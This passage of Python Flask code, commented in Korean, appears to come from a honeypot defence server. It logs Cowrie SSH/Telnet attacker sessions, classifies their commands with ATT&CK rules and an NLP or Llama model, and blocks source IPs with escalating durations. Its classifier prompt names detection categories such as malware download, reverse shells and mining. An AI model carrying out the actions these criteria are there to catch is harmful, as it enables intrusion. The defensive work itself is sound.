from flask import Flask, request, jsonify
import subprocess
import re
import os
import time
import json
import base64
import queue
import ipaddress
import threading
from functools import wraps
from collections import OrderedDict, defaultdict
from datetime import datetime, timezone, timedelta
import mysql.connector
from mysql.connector import pooling
import requests

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.exceptions import InvalidTag
except ImportError:  # pip3 install cryptography
    AESGCM = None
    InvalidTag = Exception


# ==========================================
# 0-0. 비밀값 로더 (코드에 비밀번호/키를 하드코딩하지 않음)
#   우선순위: 실제 환경변수 > ~/.honeyguard.env (또는 HONEYGUARD_ENV_FILE) 파일
#   파일 형식: KEY=VALUE (한 줄에 하나, # 주석 가능), 권한은 chmod 600 권장
# ==========================================
def _load_env_file():
    path = os.environ.get('HONEYGUARD_ENV_FILE', os.path.expanduser('~/.honeyguard.env'))
    if not os.path.isfile(path):
        return
    with open(path, 'r', encoding='utf-8') as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith('#') or '=' not in line:
                continue
            k, v = line.split('=', 1)
            os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))


_load_env_file()

app = Flask(__name__)
app.config['MAX_CONTENT_LENGTH'] = 2 * 1024 * 1024  # 요청 본문 최대 2MB (메모리 보호)

# ==========================================
# 0. 환경 설정 (로컬 Ollama Llama 3.2, AWS RDS, 재범 가중 처벌 설정)
# ==========================================
OLLAMA_BASE_URL = os.environ.get("OLLAMA_BASE_URL", "http://localhost:11434")
OLLAMA_MODEL = os.environ.get("OLLAMA_MODEL", "llama3.2")
OLLAMA_HEADERS = {
    "Content-Type": "application/json",
    "ngrok-skip-browser-warning": "true",
    "User-Agent": "HoneyGuard-SOAR/1.0"
}

DB_CONFIG = {
    'host': os.environ.get('COWRIE_DB_HOST', 'localhost'),
    'user': os.environ.get('COWRIE_DB_USER', 'admin'),
    'password': os.environ.get('COWRIE_DB_PASSWORD', ''),   # [보안] 비밀번호는 env 파일에서만 읽음
    'database': os.environ.get('COWRIE_DB_NAME', 'cowrie'),
    'connection_timeout': 5,
}

# Oracle <-> AWS 공유 암호화 키 (base64 인코딩된 32바이트 = AES-256)
SOAR_SHARED_KEY_B64 = os.environ.get('SOAR_SHARED_KEY', '')
ALLOW_PLAINTEXT = os.environ.get('SOAR_ALLOW_PLAINTEXT', '0') == '1'   # 전환 기간에만 1
REPLAY_WINDOW_SEC = int(os.environ.get('SOAR_REPLAY_WINDOW', '120'))  # 허용 시계 오차/재전송 창

# 장애 감지(heartbeat) 설정
SENSOR_TIMEOUT_SEC = int(os.environ.get('SOAR_SENSOR_TIMEOUT', '300'))       # 오라클 신호가 5분 없으면 장애
COWRIE_STALE_SEC = int(os.environ.get('SOAR_COWRIE_STALE', '3600'))         # Cowrie 로그가 1시간 멈추면 장애 의심
AI_HEALTH_INTERVAL_SEC = int(os.environ.get('SOAR_AI_HEALTH_INTERVAL', '300'))  # AI 연결 점검 주기 (5분)

# Slack 알림은 slack_notifier.py 가 담당 (SLACK_WEBHOOK_URL 이 비어 있으면 자동으로 꺼짐)

# 절대 차단하면 안 되는 IP (관리자 공인 IP, Oracle 서버 IP 등 쉼표 구분)
NEVER_BLOCK_IPS = {ip.strip() for ip in os.environ.get('SOAR_NEVER_BLOCK', '').split(',') if ip.strip()}

LOG_DIR = os.path.expanduser('~/cowrie_log')

# [핵심] 기본 차단 시간 및 재범 횟수에 따른 3배수(Exponential Backoff) 설정
BASE_BLOCK_TTL_HOURS = 24       # 초범(1회차): 24시간 (1일)
REPEAT_TTL_MULTIPLIER = 3       # 재범 배수: 3배수 (1회=24h, 2회=72h, 3회=216h, 4회=648h ...)
MAX_BLOCK_TTL_HOURS = 2160      # 최대 상한선: 2160시간 (90일)

# 2차 AI 판정 엔진 (실험 결과 근거: experiment/results/RESULTS_SUMMARY.md)
#   nlp : 직접 학습한 DistilBERT INT8 를 EC2 에서 실행, 100점 미만 명령어 전부 판정 (권장, 노트북 불필요)
#   llm : 노트북 Ollama Llama 3.2 (ngrok), 30~99점만 판정 (이전 방식)
AI_ENGINE = os.environ.get('SOAR_AI_ENGINE', 'nlp').strip().lower()
# 1차 룰 v2: 점수 대신 ATT&CK 공격 단계 수(stages) 사용. llm 모드는 단계 1개 이상만 AI 위임
AI_MIN_STAGE = 0 if AI_ENGINE == 'nlp' else 1
BRUTE_FORCE_THRESHOLD = 20
BRUTE_FORCE_WINDOW_SEC = 600    # 10분 안에 20회 실패 시 차단 (오래된 실패는 자동 리셋)
EXPIRY_CHECK_INTERVAL_SEC = 60  # 만료 IP 자동 해제 점검 주기 (60초)

# AI 비동기 큐 설정 (요청 스레드가 AI 응답 60초를 기다리지 않도록 분리)
AI_QUEUE_MAX = 500 if AI_ENGINE == 'nlp' else 200   # NLP 는 명령어당 수십 ms 라 큐가 빨리 비워짐
AI_VERDICT_CACHE_TTL_SEC = 6 * 3600
AI_FAIL_REASON = "AI 판정 실패 (NLP 모델 로드 오류 또는 LLM 통신/해석 실패)"
AI_LABEL = "NLP DistilBERT-INT8" if AI_ENGINE == 'nlp' else f"Ollama {os.environ.get('OLLAMA_MODEL', 'llama3.2')}"

# [폭주 대비] 센서 장애 복구 시 밀린 로그가 한꺼번에 들어오는 상황 (교수님 피드백 Q1)
BACKLOG_SEC = int(os.environ.get('SOAR_BACKLOG_SEC', '300'))        # 5분 이상 지난 이벤트 = 지연 로그
INGEST_CONCURRENCY = int(os.environ.get('SOAR_INGEST_CONCURRENCY', '2'))  # 동시에 처리할 로그 배치 수
_ingest_sem = threading.BoundedSemaphore(INGEST_CONCURRENCY)
_backlog = {"events": 0, "blocks": 0, "first": 0, "last": 0}
_backlog_lock = threading.Lock()


# ==========================================
# 0-1. 1GB RAM 환경용 크기 제한 캐시 (오래된 항목부터 자동 삭제)
# ==========================================
class BoundedCache:
    def __init__(self, maxsize):
        self.maxsize = maxsize
        self._d = OrderedDict()
        self._lock = threading.Lock()

    def get(self, key, default=None):
        with self._lock:
            return self._d.get(key, default)

    def put(self, key, value):
        with self._lock:
            self._d[key] = value
            self._d.move_to_end(key)
            while len(self._d) > self.maxsize:
                self._d.popitem(last=False)

    def pop(self, key, default=None):
        with self._lock:
            return self._d.pop(key, default)

    def __contains__(self, key):
        with self._lock:
            return key in self._d


failed_logins = BoundedCache(20000)       # ip -> (count, first_fail_ts)
session_proto_cache = BoundedCache(20000) # 세션별 프로토콜
ip_proto_cache = BoundedCache(20000)      # IP별 프로토콜
seen_event_uids = BoundedCache(50000)     # 재전송 시 중복 저장 방지
ai_verdict_cache = BoundedCache(2000)     # 명령어 -> (verdict, reason, ts)
blocked_ips_cache = set()
blocked_lock = threading.Lock()
log_file_lock = threading.Lock()
db_pool = None
db_pool_lock = threading.Lock()

ai_queue = queue.Queue(maxsize=AI_QUEUE_MAX)
ai_pending = set()
ai_pending_lock = threading.Lock()


# ==========================================
# 0-2. DB 커넥션 풀 관리 (1GB RAM: 풀 크기 4)
# ==========================================
def get_db_conn():
    global db_pool
    try:
        if db_pool is None:
            with db_pool_lock:
                if db_pool is None:
                    db_pool = pooling.MySQLConnectionPool(
                        pool_name="soar_pool",
                        pool_size=4,
                        pool_reset_session=True,
                        **DB_CONFIG
                    )
        return db_pool.get_connection()
    except Exception:
        return mysql.connector.connect(**DB_CONFIG)


def _close(conn):
    try:
        if conn and conn.is_connected():
            conn.close()
    except Exception:
        pass


# ==========================================
# 0-3. 수신 보안: AES-256-GCM 복호화 + 타임스탬프/nonce 재전송 공격 방지
# ==========================================
_aes = None
_nonce_seen = {}
_nonce_lock = threading.Lock()


def _init_crypto():
    global _aes
    if AESGCM is None:
        raise SystemExit("[실행 오류] cryptography 패키지가 필요합니다: pip3 install cryptography")
    try:
        key = base64.b64decode(SOAR_SHARED_KEY_B64)
    except Exception:
        key = b''
    if len(key) != 32:
        raise SystemExit("[실행 오류] SOAR_SHARED_KEY(base64 32바이트)가 설정되지 않았습니다. DEPLOY_GUIDE.md 참고")
    _aes = AESGCM(key)


def _remember_nonce(nonce, now):
    """처음 보는 nonce면 True, 이미 사용된 nonce(재전송 공격)면 False"""
    with _nonce_lock:
        if nonce in _nonce_seen:
            return False
        _nonce_seen[nonce] = now
        if len(_nonce_seen) > 20000:
            cutoff = now - REPLAY_WINDOW_SEC * 2
            for n in [n for n, t in _nonce_seen.items() if t < cutoff]:
                del _nonce_seen[n]
        return True


def open_envelope():
    """요청 본문을 복호화하여 (데이터, 에러응답) 반환.
    봉투 형식: {"v":1, "ts":<unix초>, "n":<b64 12바이트 nonce>, "ct":<b64 암호문+태그>}
    AAD = "honeyguard|v1|<요청경로>|<ts>"  -> 다른 엔드포인트로 옮겨 재사용 불가"""
    env = request.get_json(silent=True)
    if not isinstance(env, dict):
        return None, (jsonify({"error": "bad request"}), 400)

    if 'ct' not in env:
        if ALLOW_PLAINTEXT:
            return env, None
        return None, (jsonify({"error": "encryption required"}), 401)

    try:
        ts = int(env.get('ts', 0))
        nonce = base64.b64decode(env['n'])
        ct = base64.b64decode(env['ct'])
    except Exception:
        return None, (jsonify({"error": "bad envelope"}), 400)

    now = int(time.time())
    if abs(now - ts) > REPLAY_WINDOW_SEC or len(nonce) != 12:
        return None, (jsonify({"error": "unauthorized"}), 401)

    aad = f"honeyguard|v1|{request.path}|{ts}".encode()
    try:
        plain = _aes.decrypt(nonce, ct, aad)
    except InvalidTag:
        print(f"[보안 경고] 복호화 실패(위조/키 불일치) 요청 차단: {request.remote_addr}")
        return None, (jsonify({"error": "unauthorized"}), 401)

    if not _remember_nonce(nonce, now):
        print(f"[보안 경고] 재전송(Replay) 공격 탐지 및 차단: {request.remote_addr}")
        return None, (jsonify({"error": "replay"}), 401)

    try:
        return json.loads(plain.decode('utf-8')), None
    except Exception:
        return None, (jsonify({"error": "bad payload"}), 400)


def local_only(fn):
    """관리/진단용 API는 서버 내부(127.0.0.1)에서 직접 호출할 때만 허용 (Nginx 경유 요청 거부)"""
    @wraps(fn)
    def wrapper(*args, **kwargs):
        proxied = request.headers.get('X-Forwarded-For') or request.headers.get('X-Real-IP')
        if request.remote_addr not in ('127.0.0.1', '::1') or proxied:
            return jsonify({"error": "not found"}), 404
        return fn(*args, **kwargs)
    return wrapper


def is_valid_public_ip(ip):
    try:
        addr = ipaddress.ip_address(str(ip))
    except ValueError:
        return False
    return not (addr.is_private or addr.is_loopback or addr.is_reserved
                or addr.is_multicast or addr.is_unspecified or addr.is_link_local)


# ==========================================
# 1. AWS RDS 초기 데이터베이스 및 테이블 자동 생성 + 활성 차단 캐시 복원
# ==========================================
def init_rds_tables():
    os.makedirs(LOG_DIR, exist_ok=True)
    conn = None
    try:
        init_cfg = {k: v for k, v in DB_CONFIG.items() if k != 'database'}
        conn = mysql.connector.connect(**init_cfg)
        cursor = conn.cursor()
        db_name = DB_CONFIG['database']
        cursor.execute(f"CREATE DATABASE IF NOT EXISTS `{db_name}` DEFAULT CHARACTER SET utf8mb4")
        cursor.execute(f"USE `{db_name}`")

        cursor.execute("""
            CREATE TABLE IF NOT EXISTS sessions (
                id VARCHAR(64) PRIMARY KEY,
                ip VARCHAR(45) NOT NULL,
                client VARCHAR(50) NULL DEFAULT NULL
            ) DEFAULT CHARSET=utf8mb4
        """)
        try:
            cursor.execute("ALTER TABLE sessions MODIFY COLUMN client VARCHAR(50) NULL DEFAULT NULL")
        except Exception:
            pass
        # sync_sessions 의 "WHERE ip IN (...)" 고속화
        try:
            cursor.execute("CREATE INDEX idx_sessions_ip ON sessions (ip)")
        except Exception:
            pass

        cursor.execute("""
            CREATE TABLE IF NOT EXISTS auth (
                id INT AUTO_INCREMENT PRIMARY KEY,
                session VARCHAR(64) NOT NULL,
                timestamp DATETIME NOT NULL,
                success TINYINT NOT NULL,
                username VARCHAR(255),
                password VARCHAR(255),
                INDEX idx_auth_ts (timestamp),
                INDEX idx_auth_sess (session)
            ) DEFAULT CHARSET=utf8mb4
        """)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS input (
                id INT AUTO_INCREMENT PRIMARY KEY,
                session VARCHAR(64) NOT NULL,
                timestamp DATETIME NOT NULL,
                input TEXT,
                INDEX idx_input_ts (timestamp),
                INDEX idx_input_sess (session)
            ) DEFAULT CHARSET=utf8mb4
        """)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS guard_blocks (
                id INT AUTO_INCREMENT PRIMARY KEY,
                ip VARCHAR(45) NOT NULL,
                blocked_ts BIGINT NOT NULL,
                expires_ts BIGINT NOT NULL,
                method VARCHAR(32), score INT, summary VARCHAR(255), reason TEXT,
                released TINYINT NOT NULL DEFAULT 0, released_ts BIGINT NULL,
                UNIQUE KEY uq_ip_ts (ip, blocked_ts),
                KEY idx_released (released),
                KEY idx_ip (ip)
            ) DEFAULT CHARSET=utf8mb4
        """)
        # MITRE ATT&CK 기법 ID 컬럼 (예: "T1105, T1059.004") - 기존 테이블에도 자동 추가
        try:
            cursor.execute("ALTER TABLE guard_blocks ADD COLUMN mitre VARCHAR(255) NULL")
        except Exception:
            pass

        # [핵심 보정] 과거 guard_blocks 레코드의 재범 3배수 TTL 정밀 보정 (기존 로직 유지, 시작 시 1회)
        cursor.execute("SELECT id, ip, blocked_ts, expires_ts, released FROM guard_blocks ORDER BY blocked_ts ASC, id ASC")
        all_blk_rows = cursor.fetchall()
        ip_cnt_map = defaultdict(int)
        repaired_cnt = 0
        for b_id, b_ip, b_ts, e_ts, b_rel in all_blk_rows:
            prev_c = ip_cnt_map[b_ip]
            ip_cnt_map[b_ip] += 1
            expected_ttl_sec = min(int(BASE_BLOCK_TTL_HOURS * (REPEAT_TTL_MULTIPLIER ** prev_c)), MAX_BLOCK_TTL_HOURS) * 3600
            b_ts_int = int(b_ts or 0)
            e_ts_int = int(e_ts or 0)
            if b_ts_int > 0 and (e_ts_int - b_ts_int < expected_ttl_sec) and e_ts_int != 1:
                cursor.execute("UPDATE guard_blocks SET expires_ts = %s WHERE id = %s", (b_ts_int + expected_ttl_sec, b_id))
                repaired_cnt += 1
            elif e_ts_int == 1 and b_ts_int > 0:
                cursor.execute("UPDATE guard_blocks SET expires_ts = %s, released = 1 WHERE id = %s", (b_ts_int + expected_ttl_sec, b_id))
                repaired_cnt += 1
        del all_blk_rows, ip_cnt_map

        if repaired_cnt > 0:
            print(f"[DB 보정] 만료 예정 시각(TTL) 누락 레코드 {repaired_cnt}건 복원 완료!")

        now_ts = int(time.time())
        cursor.execute("SELECT DISTINCT ip FROM guard_blocks WHERE released = 0 AND expires_ts > %s", (now_ts,))
        with blocked_lock:
            for r in cursor.fetchall():
                if r[0]:
                    blocked_ips_cache.add(r[0])

        conn.commit()
        cursor.close()
        print(f"[DB] AWS RDS(cowrie) 테이블 세팅 완료! (현재 활성 차단 IP 캐시 복원: {len(blocked_ips_cache)}개)")
    except Exception as e:
        print(f"[DB 초기화 에러] {e}")
    finally:
        _close(conn)


# ==========================================
# 1-1. 로컬 로그 파일 아카이빙 (cowrie.json / cowrie.json.YYYY-MM-DD)
# ==========================================
def archive_log_to_daily_file(event_id, src_ip, timestamp, username, password, command, protocol, cowrie_session):
    if not src_ip or not event_id:
        return
    try:
        today_utc = datetime.now(timezone.utc).strftime('%Y-%m-%d')
        ts_str = str(timestamp).strip() if timestamp else datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%SZ')
        date_part = ts_str[:10] if len(ts_str) >= 10 and ts_str[4] == '-' else today_utc

        proto_norm = 'telnet' if 'TELNET' in str(protocol or '').upper() else 'ssh'
        sid = cowrie_session if cowrie_session else f"sess_{src_ip}_{proto_norm}"

        record = {"eventid": event_id, "src_ip": src_ip, "session": sid,
                  "timestamp": ts_str, "protocol": proto_norm}
        if event_id in ('cowrie.login.failed', 'cowrie.login.success'):
            record["username"] = username or ""
            record["password"] = password or ""
        elif event_id == 'cowrie.command.input':
            record["input"] = command or ""

        if date_part >= today_utc:
            file_path = os.path.join(LOG_DIR, "cowrie.json")
        else:
            file_path = os.path.join(LOG_DIR, f"cowrie.json.{date_part}")

        line = json.dumps(record, ensure_ascii=False) + "\n"
        with log_file_lock:
            with open(file_path, 'a', encoding='utf-8') as f:
                f.write(line)
    except Exception as e:
        print(f"[로컬 로그 아카이빙 에러] {e}")


_last_backfill_date = None


def backfill_log_files_from_rds(force=False):
    """[최적화] 기존에는 60초마다 과거 로그 최대 7만 행을 매번 메모리로 읽었음.
    -> 이제 서버 시작 시 + UTC 날짜가 바뀔 때(하루 1회)만 실행하고,
       '파일이 아직 없는 날짜'만 인덱스를 타는 범위 조건으로 조회합니다."""
    global _last_backfill_date
    today_utc = datetime.now(timezone.utc).strftime('%Y-%m-%d')
    if not force and _last_backfill_date == today_utc:
        return
    conn = None
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        today_archive = os.path.join(LOG_DIR, f"cowrie.json.{today_utc}")
        if os.path.exists(today_archive):
            try:
                os.remove(today_archive)
            except OSError:
                pass

        conn = get_db_conn()
        cursor = conn.cursor(dictionary=True)

        # 1) 데이터가 있는 과거 날짜 목록만 가볍게 조회
        cursor.execute("""
            SELECT DISTINCT DATE(timestamp) AS d FROM auth WHERE timestamp < %s
            UNION SELECT DISTINCT DATE(timestamp) AS d FROM input WHERE timestamp < %s
        """, (today_utc, today_utc))
        dates = sorted({r['d'].strftime('%Y-%m-%d') for r in cursor.fetchall() if r.get('d')})

        missing = []
        for d in dates:
            p = os.path.join(LOG_DIR, f"cowrie.json.{d}")
            if not os.path.exists(p) or os.path.getsize(p) == 0:
                missing.append(d)

        proto_sql = "CASE WHEN s.client IS NULL OR UPPER(s.client) LIKE '%TELNET%' THEN 'telnet' ELSE 'ssh' END"
        created_files = 0
        for d in missing:
            d_next = (datetime.strptime(d, '%Y-%m-%d') + timedelta(days=1)).strftime('%Y-%m-%d')
            cursor.execute(f"""
                SELECT a.timestamp, s.id AS session, s.ip AS src_ip, {proto_sql} AS protocol,
                       CASE WHEN a.success = 1 THEN 'cowrie.login.success' ELSE 'cowrie.login.failed' END AS eventid,
                       a.username, a.password, NULL AS input
                FROM auth a JOIN sessions s ON a.session = s.id
                WHERE a.timestamp >= %s AND a.timestamp < %s
                ORDER BY a.timestamp ASC LIMIT 50000
            """, (d, d_next))
            rows = cursor.fetchall()
            cursor.execute(f"""
                SELECT i.timestamp, s.id AS session, s.ip AS src_ip, {proto_sql} AS protocol,
                       'cowrie.command.input' AS eventid, NULL AS username, NULL AS password, i.input
                FROM input i JOIN sessions s ON i.session = s.id
                WHERE i.timestamp >= %s AND i.timestamp < %s
                ORDER BY i.timestamp ASC LIMIT 20000
            """, (d, d_next))
            rows.extend(cursor.fetchall())
            if not rows:
                continue

            items = []
            for r in rows:
                ts_val = r['timestamp']
                ts_str = ts_val.strftime('%Y-%m-%dT%H:%M:%SZ') if hasattr(ts_val, 'strftime') else str(ts_val)
                items.append((ts_str, r))
            items.sort(key=lambda x: x[0])

            file_path = os.path.join(LOG_DIR, f"cowrie.json.{d}")
            seen_sessions = set()
            with log_file_lock:
                with open(file_path, 'w', encoding='utf-8') as f:
                    for ts_str, r in items:
                        sid = r['session']
                        if sid not in seen_sessions:
                            seen_sessions.add(sid)
                            f.write(json.dumps({"eventid": "cowrie.session.connect", "src_ip": r['src_ip'],
                                                "session": sid, "timestamp": ts_str,
                                                "protocol": r['protocol']}, ensure_ascii=False) + "\n")
                        rec = {"eventid": r['eventid'], "src_ip": r['src_ip'], "session": sid,
                               "timestamp": ts_str, "protocol": r['protocol']}
                        if r['eventid'] in ('cowrie.login.failed', 'cowrie.login.success'):
                            rec["username"] = r['username'] or ""
                            rec["password"] = r['password'] or ""
                        else:
                            rec["input"] = r['input'] or ""
                        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
            created_files += 1
            del rows, items  # 날짜 단위로 메모리 즉시 반환

        cursor.close()
        _last_backfill_date = today_utc
        if created_files > 0:
            print(f"[아카이브] RDS 기록 기반 과거 로그 파일 {created_files}개 자동 생성 완료! ({LOG_DIR})")
    except Exception as e:
        print(f"[아카이브 백필 에러] {e}")
    finally:
        _close(conn)


# ==========================================
# 2. 대시보드용 실시간 로그 DB 저장 (Telnet/SSH 분리)
# ==========================================
def save_raw_log_to_rds(event_id, src_ip, timestamp, username, password, command, protocol, cowrie_session,
                        cursor=None):
    """cursor 를 넘기면(배치 수신) 그 연결에서 실행만 하고 commit 은 호출한 쪽이 한 번에 처리"""
    if not src_ip:
        return
    conn = None
    shared = cursor is not None
    try:
        if not shared:
            conn = get_db_conn()
            cursor = conn.cursor()

        raw_proto = str(protocol or '').strip().upper()
        if raw_proto in ('TELNET', 'SSH'):
            if cowrie_session:
                session_proto_cache.put(cowrie_session, raw_proto)
            ip_proto_cache.put(src_ip, raw_proto)

        resolved_proto = (
            session_proto_cache.get(cowrie_session)
            or (raw_proto if raw_proto in ('TELNET', 'SSH') else None)
            or ip_proto_cache.get(src_ip)
            or 'SSH'
        )
        is_telnet = ('TELNET' in resolved_proto)
        session_id = cowrie_session if cowrie_session else f"sess_{src_ip}_{'telnet' if is_telnet else 'ssh'}"
        client_val = None if is_telnet else 'SSH'
        ts_fmt = (str(timestamp).split('.')[0].replace('T', ' ').replace('Z', '').strip()
                  if timestamp else time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime()))

        if is_telnet or event_id == 'cowrie.session.connect':
            cursor.execute(
                "INSERT INTO sessions (id, ip, client) VALUES (%s, %s, %s) ON DUPLICATE KEY UPDATE client=VALUES(client)",
                (session_id, src_ip, client_val)
            )
            if is_telnet:
                cursor.execute(
                    "UPDATE sessions SET client = NULL WHERE ip = %s AND (id = %s OR id LIKE %s)",
                    (src_ip, session_id, f"sess_{src_ip}%")
                )
        else:
            cursor.execute("INSERT IGNORE INTO sessions (id, ip, client) VALUES (%s, %s, %s)",
                           (session_id, src_ip, client_val))

        if event_id in ('cowrie.login.success', 'cowrie.login.failed'):
            success = 1 if event_id == 'cowrie.login.success' else 0
            cursor.execute(
                "INSERT INTO auth (session, timestamp, success, username, password) VALUES (%s, %s, %s, %s, %s)",
                (session_id, ts_fmt, success, (username or '')[:255], (password or '')[:255])
            )
        elif event_id == 'cowrie.command.input':
            cursor.execute("INSERT INTO input (session, timestamp, input) VALUES (%s, %s, %s)",
                           (session_id, ts_fmt, command or ''))
        if not shared:
            conn.commit()
            cursor.close()

        archive_log_to_daily_file(event_id, src_ip, timestamp, username, password, command, resolved_proto, session_id)
    except (mysql.connector.errors.InterfaceError, mysql.connector.errors.OperationalError):
        if shared:
            raise          # 연결 장애: 배치 전체를 실패 처리해 센서가 다시 보내게 함
        print("[로그 DB 저장 에러] DB 연결 실패")
    except Exception as e:
        print(f"[로그 DB 저장 에러] {e}")   # 이벤트 1건 형식 문제는 건너뛰고 배치는 계속
    finally:
        if not shared:
            _close(conn)


# ==========================================
# 2-1. 과거 잘못 저장된 Telnet 세션 일괄 소급 보정 (암호화 수신 필수)
# ==========================================
@app.route('/api/sync_sessions', methods=['POST'])
def sync_sessions():
    data, err = open_envelope()
    if err:
        return err
    items = (data or {}).get('telnet_sessions', [])
    if not items:
        return jsonify({"status": "empty", "updated": 0}), 200

    conn = None
    updated_count = 0
    try:
        conn = get_db_conn()
        cursor = conn.cursor()
        sids = list({it.get('session') for it in items if it.get('session')})
        ips = list({it.get('src_ip') for it in items if it.get('src_ip')})
        for s in sids:
            session_proto_cache.put(s, 'TELNET')
        for ip in ips:
            ip_proto_cache.put(ip, 'TELNET')

        for col, values in (('id', sids), ('ip', ips)):
            for i in range(0, len(values), 200):
                chunk = values[i:i + 200]
                placeholders = ','.join(['%s'] * len(chunk))
                cursor.execute(f"UPDATE sessions SET client = NULL WHERE {col} IN ({placeholders}) AND client IS NOT NULL",
                               tuple(chunk))
                updated_count += cursor.rowcount

        conn.commit()
        cursor.close()
        print(f"[DB 보정 완료] Telnet 세션 {len(sids)}개 / IP {len(ips)}개 -> {updated_count}건 Telnet(NULL) 전환")
        return jsonify({"status": "synced", "updated": updated_count}), 200
    except Exception as e:
        print(f"[DB 보정 에러] {e}")
        return jsonify({"error": "internal error"}), 500
    finally:
        _close(conn)


# ==========================================
# 3. 1차 룰 (v2, 2026-11-21): 점수 없음, MITRE ATT&CK 전술 기반 -> rule_engine.py
#    R1 단독 확정 기법 즉시 차단 / R2 서로 다른 전술 2개 이상 연결 시 즉시 차단 / 나머지 2차 AI
# ==========================================
from rule_engine import RULE_LABELS, classify_command, tactic_names, RULE_STAGE_MIN  # noqa: E402
from slack_notifier import SlackNotifier  # noqa: E402
from mitre_map import mitre_ids, format_ids, BRUTE_FORCE  # noqa: E402
slack = SlackNotifier(rule_labels=RULE_LABELS)


def make_summary(kind, rules=None, fails=0, ai_reason=''):
    labels = ', '.join(RULE_LABELS.get(r, r) for r in (rules or [])[:3])
    if kind == 'rule':
        return f"악성 행위 탐지: {labels}"[:250]
    elif kind == 'brute':
        return f"무차별 대입: 로그인 실패 {fails}회"[:250]
    return f"AI 판단: {labels or '의심 행위'} ({ai_reason[:60]})"[:250]


# ==========================================
# 4. 로컬 AI 심층 검증 (Ngrok -> Mint Linux Llama 3.2)
# ==========================================
_ollama_http = requests.Session()  # keep-alive로 ngrok TLS 핸드셰이크 재사용


def evaluate_with_ai(command):
    cmd_short = str(command).strip()[:300]
    prompt = (
        f"Honeypot shell command: {cmd_short}\n"
        "Block if malware download/exec, reverse shell, persistence, evasion, or mining. "
        "Allow plain recon (ls, whoami, uname).\n"
        'Reply ONLY with JSON in English: {"verdict": "BLOCK" or "ALLOW", "reason": "<max 10 English words>"}'
    )
    try:
        payload = {
            "model": OLLAMA_MODEL, "prompt": prompt, "stream": False, "format": "json",
            "keep_alive": "30m",
            "options": {"temperature": 0.1, "num_predict": 50, "num_ctx": 512}
        }
        res = _ollama_http.post(f"{OLLAMA_BASE_URL}/api/generate", headers=OLLAMA_HEADERS, json=payload, timeout=60)
        if res.status_code == 200:
            content = res.json().get("response", "").strip()
            m = re.search(r'\{.*?\}', content, re.S)
            if m:
                obj = json.loads(m.group(0))
                v = str(obj.get('verdict', '')).strip().upper()
                if v not in ('BLOCK', 'ALLOW'):
                    v = 'BLOCK' if 'BLOCK' in v else 'ALLOW'
                return v, str(obj.get('reason', ''))[:200]
            print(f"[로컬 AI 응답 형식 오류] raw={content[:150]}")
        else:
            print(f"[로컬 AI HTTP 오류] status={res.status_code} | body={res.text[:200]}")
    except Exception as e:
        print(f"[로컬 AI 통신 에러] {e}")
    return "ALLOW", AI_FAIL_REASON


def evaluate_with_nlp(command):
    try:
        import nlp_judge
        bad, prob = nlp_judge.predict(command)
        return ("BLOCK" if bad else "ALLOW"), f"NLP 모델 악성 확률 {prob * 100:.0f}%"
    except Exception as e:
        print(f"[NLP 판정 오류] {e}")
        return "ALLOW", AI_FAIL_REASON


def judge_command(command):
    """설정된 엔진(SOAR_AI_ENGINE)으로 2차 판정"""
    return evaluate_with_nlp(command) if AI_ENGINE == 'nlp' else evaluate_with_ai(command)


def _apply_ai_verdict(src_ip, command, score, rules, verdict, ai_reason, tag='', notify=True):
    if verdict == 'BLOCK':
        reason = f"룰: {', '.join(rules)} / AI: {ai_reason}"
        summary = make_summary('ai', rules, ai_reason=ai_reason)
        block_ip_iptables(src_ip, "2차 AI 검증", score, summary, reason, format_ids(mitre_ids(command)), notify=notify)
    else:
        print(f"  -> AI 판정 ALLOW{tag} (통과) | {src_ip} | {command[:80]}")


def enqueue_ai_check(src_ip, command, score, rules, notify=True):
    """[최적화] AI 판정은 백그라운드 워커 1개가 순서대로 처리 (요청은 즉시 응답).
    같은 명령어는 6시간 동안 판정 결과를 재사용하여 Ollama 호출을 대폭 절감."""
    key = str(command).strip()[:300]
    cached = ai_verdict_cache.get(key)
    if cached and time.time() - cached[2] < AI_VERDICT_CACHE_TTL_SEC:
        _apply_ai_verdict(src_ip, command, score, rules, cached[0], cached[1], tag=' [캐시]', notify=notify)
        return "cached"
    with ai_pending_lock:
        if (src_ip, key) in ai_pending:
            return "pending"
        ai_pending.add((src_ip, key))
    try:
        ai_queue.put_nowait((src_ip, command, score, rules, key, notify))
        return "queued"
    except queue.Full:
        with ai_pending_lock:
            ai_pending.discard((src_ip, key))
        print(f"[AI 큐 포화] {src_ip} 명령어 AI 검증 생략 (큐 {AI_QUEUE_MAX}개 초과)")
        return "dropped"


def ai_worker():
    while True:
        src_ip, command, score, rules, key, notify = ai_queue.get()
        try:
            if is_ip_currently_blocked(src_ip):
                continue
            print(f"  -> [AI 워커] ATT&CK 단계 {score}개: {AI_LABEL} 검증 중... (대기 {ai_queue.qsize()}건)")
            verdict, ai_reason = judge_command(command)
            if ai_reason != AI_FAIL_REASON:
                ai_verdict_cache.put(key, (verdict, ai_reason, time.time()))
            _apply_ai_verdict(src_ip, command, score, rules, verdict, ai_reason, notify=notify)
        except Exception as e:
            print(f"[AI 워커 오류] {e}")
        finally:
            with ai_pending_lock:
                ai_pending.discard((src_ip, key))
            ai_queue.task_done()


# ==========================================
# 5. 커널 방화벽 차단 + 재범 3배수 TTL + 만료 자동 해제
# ==========================================
def calculate_repeat_ttl(cursor, ip):
    cursor.execute("SELECT COUNT(*) FROM guard_blocks WHERE ip = %s", (ip,))
    row = cursor.fetchone()
    prev_count = int(row[0]) if row and row[0] is not None else 0
    ttl_hours = min(int(BASE_BLOCK_TTL_HOURS * (REPEAT_TTL_MULTIPLIER ** prev_count)), MAX_BLOCK_TTL_HOURS)
    return prev_count + 1, prev_count, ttl_hours


def save_block_to_rds(ip, method, score, summary, reason, mitre=''):
    conn = None
    try:
        conn = get_db_conn()
        cursor = conn.cursor()
        now_ts = int(time.time())
        offense_num, prev_count, ttl_hours = calculate_repeat_ttl(cursor, ip)
        expires_ts = now_ts + (ttl_hours * 3600)

        if offense_num > 1:
